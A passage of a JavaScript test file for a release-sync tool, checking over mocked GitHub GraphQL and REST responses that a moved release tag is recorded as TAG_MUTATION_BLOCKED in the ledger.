                    refs: { nodes: [{ name: 'v2.4.1', target: { oid: SHA_242, committedDate: '2026-12-09T00:00:00Z' } }] },
                  },
                ],
                slug_0: {
                  id: 'R_kgDOV8u88Q',
                  databaseId: 1472969969,
                  name: 'agy-archive-manager',
                  nameWithOwner: 'YukiKaguraA/agy-archive-manager',
                  url: 'https://github.com/YukiKaguraA/agy-archive-manager',
                  isArchived: false,
                  isDisabled: false,
                  isTemplate: false,
                  pushedAt: '2026-12-09T00:00:00Z',
                  stargazerCount: 88,
                  owner: { login: 'YukiKaguraA', databaseId: 299237637 },
                  defaultBranchRef: { name: 'main', target: { oid: SHA_250, committedDate: '2026-12-09T00:00:00Z' } },
                  releases: { nodes: [] },
                  refs: { nodes: [] },
                },
                rateLimit: { cost: 1, remaining: 4999, resetAt: '2026-12-09T02:00:00Z' },
              },
            }),
            { status: 200 },
          );
        }
        throw new Error(`Unexpected URL: ${url}`);
      },
    });
    assert.ok(res.events.includes('TAG_MUTATION_BLOCKED:archive-manager@v2.4.1'));
    const savedLedger = JSON.parse(readFileSync(join(gqlRoot, 'state', 'ledger.json'), 'utf8'));
    assert.equal(savedLedger.entries['archive-manager'].status, 'TAG_MUTATION_BLOCKED');
  } finally {
    rmSync(gqlRoot, { recursive: true, force: true });
  }

  // 2. REST path
  const restRoot = mkdtempSync(join(tmpdir(), 'agy-rest-locked-mut-'));
  try {
    mkdirSync(join(restRoot, 'state'), { recursive: true });
    writeFileSync(join(restRoot, 'state', 'ledger.json'), JSON.stringify(ledger, null, 2));
    writeFileSync(join(restRoot, 'state', 'versions-lock.json'), JSON.stringify(versionsLock, null, 2));

    const repoMeta = {
      id: 1472969969,
      node_id: 'R_kgDOV8u88Q',
      full_name: 'YukiKaguraA/agy-archive-manager',
      owner: { id: 299237637, login: 'YukiKaguraA' },
      archived: false,
      disabled: false,
      stargazers_count: 88,
    };
    const res = await syncAllRegisteredReleases({
      repoRoot: restRoot,
      token: '',
      useGraphql: false,
      nowIso: '2026-12-09T01:31:00Z',
      fetchImpl: async (url) => {
        const s = String(url);
        if (
          s === 'https://api.github.com/repositories/1472969969' ||
          s === 'https://api.github.com/repos/YukiKaguraA/agy-archive-manager'
        ) {
          return new Response(JSON.stringify(repoMeta), { status: 200 });
        }
        if (s === 'https://api.github.com/repositories/1472969969/releases?per_page=10') {
          return new Response(
            JSON.stringify([{ tag_name: 'v2.4.1', draft: false, prerelease: true, published_at: '2026-12-01T00:00:00Z', assets: [] }]),
            { status: 200 },
          );
        }
        if (s === 'https://api.github.com/repositories/1472969969/tags?per_page=10') {
          return new Response(JSON.stringify([{ name: 'v2.4.1', commit: { sha: SHA_242 } }]), { status: 200 });
        }
        throw new Error(`Unexpected URL: ${s}`);
      },
    });
    assert.ok(res.events.includes('TAG_MUTATION_BLOCKED:archive-manager@v2.4.1'));
    const savedLedger = JSON.parse(readFileSync(join(restRoot, 'state', 'ledger.json'), 'utf8'));
    assert.equal(savedLedger.entries['archive-manager'].status, 'TAG_MUTATION_BLOCKED');
  } finally {
    rmSync(restRoot, { recursive: true, force: true });
  }
});
